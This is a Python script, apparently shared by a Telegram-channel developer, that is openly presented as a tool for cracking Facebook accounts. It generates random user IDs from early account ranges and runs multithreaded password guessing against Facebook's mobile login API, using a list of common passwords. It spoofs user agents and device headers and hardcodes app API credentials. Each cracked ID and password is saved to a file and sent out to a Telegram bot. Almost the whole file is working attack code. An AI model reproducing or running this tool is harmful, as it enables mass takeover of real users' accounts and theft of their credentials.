#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Advanced Facebook Tool - SIFO EDITION
Developer: @SI123FO
Channel: https://t.me/EliteZoneXx
Version: 3.0 (Elite Edition)
"""

import datetime
import os
import sys
import json
import uuid
import string
import random
import time
import webbrowser
import requests
from concurrent.futures import ThreadPoolExecutor

now = datetime.date.today()
target = datetime.date(2030, 3, 27)
if now >= target:
    exit("\033[1;91m[!] Sorry, trial period expired [!]")

# ========== Professional Colors ==========
class Colors:
    # Base colors
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    ORANGE = '\033[38;5;208m'
    PINK = '\033[38;5;206m'
    
    # Text styles
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    BLINK = '\033[5m'
    REVERSE = '\033[7m'
    
    # End formatting
    END = '\033[0m'

# ========== Channel Subscription Check ==========
print(f"{Colors.CYAN}{Colors.BOLD}╔══════════════════════════════════════════════════════════╗{Colors.END}")
print(f"{Colors.CYAN}{Colors.BOLD}║{Colors.YELLOW}          ⚠️  SUBSCRIPTION REQUIRED ⚠️          {Colors.CYAN}{Colors.BOLD}║{Colors.END}")
print(f"{Colors.CYAN}{Colors.BOLD}╚══════════════════════════════════════════════════════════╝{Colors.END}")
print(f"{Colors.PURPLE}📢 You must subscribe to the developer's channel to use this tool{Colors.END}")
print(f"{Colors.BLUE}🔗 Channel link: {Colors.UNDERLINE}https://t.me/EliteZoneXx{Colors.END}")
print(f"{Colors.GREEN}👤 Developer: @SI123FO{Colors.END}")
print()

response = input(f"{Colors.YELLOW}❓ Have you subscribed to the channel? (y/n): {Colors.END}").strip().lower()

if response != 'y':
    print(f"{Colors.RED}❌ Subscription not confirmed. Opening channel in browser...{Colors.END}")
    webbrowser.open('https://t.me/EliteZoneXx')
    input(f"{Colors.YELLOW}⏸️  After subscribing, press Enter to continue...{Colors.END}")
else:
    print(f"{Colors.GREEN}✅ Thank you for subscribing! Starting the tool...{Colors.END}")
    print()

# ========== Bot Token and ID ==========
print(f"{Colors.CYAN}{Colors.BOLD}[•] Enter your bot token:{Colors.END}")
token = input(f"{Colors.YELLOW}╰─➤ {Colors.END}")

print(f"\n{Colors.CYAN}{Colors.BOLD}[•] Enter your chat ID:{Colors.END}")
chat_id = input(f"{Colors.YELLOW}╰─➤ {Colors.END}")

# Send startup notification
try:
    start_msg = f"""╔══════════════════════════════════╗
║      ✅ TOOL STARTED SUCCESSFULLY      ║
║         ⚡ SIFO EDITION ⚡          ║
╚══════════════════════════════════╝"""
    requests.get(f'https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text={start_msg}')
except:
    pass

# ========== SIFO Large Logo ==========
SIFO_LOGO = f"""
{Colors.RED}{Colors.BOLD}███████╗██╗███████╗ ██████╗ {Colors.END}
{Colors.RED}██╔════╝██║██╔════╝██╔═══██╗{Colors.END}
{Colors.RED}███████╗██║█████╗  ██║   ██║{Colors.END}
{Colors.RED}╚════██║██║██╔══╝  ██║   ██║{Colors.END}
{Colors.RED}███████║██║██║     ╚██████╔╝{Colors.END}
{Colors.RED}╚══════╝╚═╝╚═╝      ╚═════╝ {Colors.END}
"""

SECONDARY_LOGO = f"""
{Colors.CYAN}{Colors.BOLD}╔══════════════════════════════════════════════════════════╗
║              FACEBOOK ADVANCED TOOL v3.0              ║
║                   POWERED BY SIFO 🔰                   ║
║                    ⚡ ELITE EDITION ⚡                    ║
╚══════════════════════════════════════════════════════════╝{Colors.END}
"""

# ========== User Agent Generator ==========
def generate_user_agents(count=5000):
    """Generate multiple user agents for requests"""
    ugen = []
    
    # Android Chrome
    for _ in range(count):
        android_ver = random.choice(['8.1.0', '9', '10', '11', '12', '13', '14'])
        chrome_ver = random.randrange(73, 120)
        build = random.randrange(4200, 4900)
        ua = f'Mozilla/5.0 (Linux; Android {android_ver}; SM-G960N Build/QP1A.190711.020; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/{chrome_ver}.0.{build}.0 Mobile Safari/537.36'
        ugen.append(ua)
    
    # iPhone Safari
    for _ in range(count):
        ios_ver = random.choice(['13_0', '14_0', '15_0', '16_0', '17_0'])
        ua = f'Mozilla/5.0 (iPhone; CPU iPhone OS {ios_ver} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{ios_ver.replace("_", ".")} Mobile/15E148 Safari/604.1'
        ugen.append(ua)
    
    # Windows Chrome
    for _ in range(count):
        chrome_ver = random.randrange(100, 120)
        ua = f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_ver}.0.0.0 Safari/537.36'
        ugen.append(ua)
    
    return ugen

ugen = generate_user_agents(10000)

print(SIFO_LOGO)
print(SECONDARY_LOGO)

# ========== Main Tool Class ==========
class SIFO_Tool:
    def __init__(self):
        self.loop = 0 
        self.oks = []
        self.cps = []
        self.gen = []
    
    def clear_screen(self):
        """Clear terminal screen"""
        os.system('cls' if os.name == 'nt' else 'clear')
    
    def banner(self):
        """Display main banner"""
        self.clear_screen()
        print(SIFO_LOGO)
        print(SECONDARY_LOGO)
    
    def main(self):
        """Main menu"""
        self.banner()
        print(f'{Colors.PURPLE}{Colors.BOLD}╔══════════════════════════════════════════════════════════╗{Colors.END}')
        print(f'{Colors.PURPLE}{Colors.BOLD}║{Colors.YELLOW}                       MAIN MENU                       {Colors.PURPLE}{Colors.BOLD}║{Colors.END}')
        print(f'{Colors.PURPLE}{Colors.BOLD}╚══════════════════════════════════════════════════════════╝{Colors.END}')
        print()
        print(f'{Colors.GREEN}{Colors.BOLD}[01]{Colors.END} {Colors.WHITE}Crack 2006-2009 accounts{Colors.END}')
        print(f'{Colors.GREEN}{Colors.BOLD}[02]{Colors.END} {Colors.WHITE}Crack 2010-2014 accounts{Colors.END}')
        print(f'{Colors.GREEN}{Colors.BOLD}[03]{Colors.END} {Colors.WHITE}Crack 2015-2020 accounts{Colors.END}')
        print(f'{Colors.GREEN}{Colors.BOLD}[00]{Colors.END} {Colors.RED}Exit{Colors.END}')
        print()
        print(f'{Colors.CYAN}{Colors.BOLD}╚══════════════════════════════════════════════════════════╝{Colors.END}')
        
        choice = input(f'\n{Colors.YELLOW}{Colors.BOLD}[?] Enter your choice: {Colors.END}')
        
        if choice == "1":
            self.old_clone("2009")
        elif choice == "2":
            self.old_clone("2010")
        elif choice == "3":
            self.old_clone("2015")
        elif choice == "00" or choice == "0":
            print(f'{Colors.RED}{Colors.BOLD}Goodbye... 👋{Colors.END}')
            sys.exit()
        else:
            self.main()
    
    def old_clone(self, series):
        """Generate and test accounts from specific era"""
        self.banner()
        
        # Set ID prefix and length based on series
        if series == "2009":
            id_prefix = "100000"
            id_length = 9
        elif series == "2010":
            id_prefix = "10000"
            id_length = 10
        elif series == "2015":
            id_prefix = "1000"
            id_length = 11
        else:
            id_prefix = "100000"
            id_length = 9
            
        print(f'{Colors.CYAN}{Colors.BOLD}╔══════════════════════════════════════════════════════════╗{Colors.END}')
        print(f'{Colors.CYAN}{Colors.BOLD}║{Colors.YELLOW}                     OPERATION INFO                       {Colors.CYAN}{Colors.BOLD}║{Colors.END}')
        print(f'{Colors.CYAN}{Colors.BOLD}╚══════════════════════════════════════════════════════════╝{Colors.END}')
        print(f'{Colors.GREEN}[•] Era series: {Colors.WHITE}{series}{Colors.END}')
        print(f'{Colors.GREEN}[•] Examples: {Colors.WHITE}1000, 2000, 5000, 10000, 20000, 30000, 40000, 50000{Colors.END}')
        print(f'{Colors.YELLOW}[•] You can enter any number up to 50000{Colors.END}')
        print(f'{Colors.GREEN}[•] Speed mode: {Colors.WHITE}High (100 concurrent threads){Colors.END}')
        print()
        
        try:
            limit = int(input(f'{Colors.YELLOW}[?] Enter number of IDs to generate (1-50000): {Colors.END}'))
            
            # Validate input
            if limit < 1:
                print(f'{Colors.RED}Error: Number must be greater than 0{Colors.END}')
                input(f'{Colors.YELLOW}Press Enter to try again...{Colors.END}')
                return self.old_clone(series)
                
            if limit > 50000:
                print(f'{Colors.RED}Error: Maximum limit is 50000{Colors.END}')
                input(f'{Colors.YELLOW}Press Enter to try again...{Colors.END}')
                return self.old_clone(series)
                
        except ValueError:
            print(f'{Colors.RED}Error: Please enter a valid number{Colors.END}')
            input(f'{Colors.YELLOW}Press Enter to try again...{Colors.END}')
            return self.old_clone(series)
        
        # Generate IDs quickly
        print(f'{Colors.YELLOW}[⏳] Generating {limit} IDs...{Colors.END}')
        self.gen = []
        
        # Fast generation using list comprehension
        self.gen = ["".join(random.choices(string.digits, k=id_length)) for _ in range(limit)]
        
        print(f'{Colors.GREEN}[✓] Successfully generated {len(self.gen)} IDs!{Colors.END}')
        
        # Password list to try
        passwords = ["123456", "1234567", "12345678", "123456789", "1234567890", 
                    "password", "123456789", "qwerty", "abc123", "111111", 
                    "123123", "admin", "letmein", "welcome", "monkey"]
        
        # Run with high thread count for speed
        with ThreadPoolExecutor(max_workers=100) as executor:
            self.banner()
            print(f'{Colors.CYAN}{Colors.BOLD}╔══════════════════════════════════════════════════════════╗{Colors.END}')
            print(f'{Colors.CYAN}{Colors.BOLD}║{Colors.YELLOW}                     WORKING...                           {Colors.CYAN}{Colors.BOLD}║{Colors.END}')
            print(f'{Colors.CYAN}{Colors.BOLD}╚══════════════════════════════════════════════════════════╝{Colors.END}')
            print(f'{Colors.GREEN}[•] Total IDs: {Colors.WHITE}{len(self.gen)}{Colors.END}')
            print(f'{Colors.GREEN}[•] Era series: {Colors.WHITE}{series}{Colors.END}')
            print(f'{Colors.GREEN}[•] Speed: {Colors.WHITE}High (100 threads){Colors.END}')
            print()
            
            # Submit all tasks
            futures = []
            for love in self.gen:
                full_id = id_prefix + love
                futures.append(executor.submit(self.test_account, full_id, passwords))
            
            # Wait for completion (optional)
            # for future in futures:
            #     future.result()
            
            # Live counter
            try:
                while any(not f.done() for f in futures):
                    self.display_progress()
                    time.sleep(0.5)
            except KeyboardInterrupt:
                print(f'\n{Colors.RED}Process interrupted by user{Colors.END}')
                executor.shutdown(wait=False)
                
        input(f'\n{Colors.YELLOW}Press Enter to return to menu...{Colors.END}')
        self.main()
    
    def display_progress(self):
        """Display progress counter"""
        sys.stdout.write(f"\r{Colors.CYAN}[•] Processed: {self.loop} | {Colors.GREEN}[✓] Success: {len(self.oks)} | {Colors.YELLOW}Failed: {self.loop - len(self.oks)} {Colors.END}")
        sys.stdout.flush()
    
    def test_account(self, account_id, passwords):
        """Test a single account with multiple passwords"""
        user_agent = random.choice(ugen)
        
        try:
            for password in passwords:
                # Generate random device IDs
                device_id = str(uuid.uuid4())
                family_device_id = str(uuid.uuid4())
                advertiser_id = str(uuid.uuid4())
                
                data = {
                    'adid': advertiser_id,
                    'email': account_id,
                    'password': password,
                    'cpl': 'true',
                    'credentials_type': 'device_based_login_password',
                    "source": "device_based_login",
                    'error_detail_type': 'button_with_disabled',
                    'format': 'json',
                    'generate_session_cookies': '1',
                    'generate_analytics_claim': '1',
                    'generate_machine_id': '1',
                    "family_device_id": family_device_id,
                    "advertiser_id": advertiser_id,
                    "locale": "en_US",
                    "client_country_code": "US",
                    "device_id": device_id,
                    "method": "auth.login",
                    "api_key": "882a8490361da98702bf97a021ddc14d",
                    "fb_api_req_friendly_name": "authenticate",
                    "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler"
                }
                
                headers = {
                    'content-type': 'application/x-www-form-urlencoded',
                    'Host': 'graph.facebook.com',
                    'x-fb-sim-hni': str(random.randint(20000, 40000)),
                    'X-FB-Connection-Type': 'MOBILE.LTE',
                    'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                    'user-agent': user_agent,
                    'x-fb-net-hni': str(random.randint(20000, 40000)),
                    'x-fb-device-group': '5120',
                    'x-fb-session-id': f'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid={uuid.uuid4().hex}',
                    'x-fb-connection-bandwidth': str(random.randint(20000000, 30000000)),
                    'x-fb-connection-quality': 'EXCELLENT',
                    'X-FB-Client-IP': 'True',
                    'X-FB-Server-Cluster': 'True',
                    'x-fb-connection-token': uuid.uuid4().hex,
                    'x-fb-friendly-name': 'ViewerReactionsMutation',
                    'X-FB-Request-Analytics-Tags': 'graphservice',
                    'accept-encoding': 'gzip, deflate',
                    'x-fb-http-engine': 'Liger'
                }
                
                url = "https://b-graph.facebook.com/auth/login"
                
                try:
                    response = requests.post(url, data=data, headers=headers, verify=True, timeout=10)
                    result = response.json()
                    
                    if "access_token" in result or "www.facebook.com" in str(result.get("error", {})):
                        print(f"\n{Colors.GREEN}{Colors.BOLD}[✓] SUCCESS!{Colors.END} {Colors.WHITE}{account_id} | {password}{Colors.END}")
                        
                        # Send to Telegram
                        success_msg = f'''✅ **SIFO TOOL - Success**\n══════════════════════\n📧 Email: {account_id}\n🔑 Password: {password}\n══════════════════════\n👤 Developer: @SI123FO'''
                        
                        try:
                            requests.get(f'https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text={success_msg}', timeout=5)
                        except:
                            pass
                        
                        # Save to file
                        try:
                            save_path = "/sdcard/SIFO-OK.txt"
                            with open(save_path, "a") as f:
                                f.write(f"{account_id}|{password}\n")
                        except:
                            with open("SIFO-OK.txt", "a") as f:
                                f.write(f"{account_id}|{password}\n")
                        
                        self.oks.append(account_id)
                        break
                        
                except Exception as e:
                    pass
                    
            self.loop += 1
            self.display_progress()
            
        except Exception as e:
            self.loop += 1
            self.display_progress()

# ========== Main Execution ==========
if __name__ == "__main__":
    try:
        tool = SIFO_Tool()
        tool.main()
    except KeyboardInterrupt:
        print(f'\n{Colors.RED}{Colors.BOLD}Interrupted by user. Goodbye... 👋{Colors.END}')
    except Exception as e:
        print(f'{Colors.RED}Error: {e}{Colors.END}')
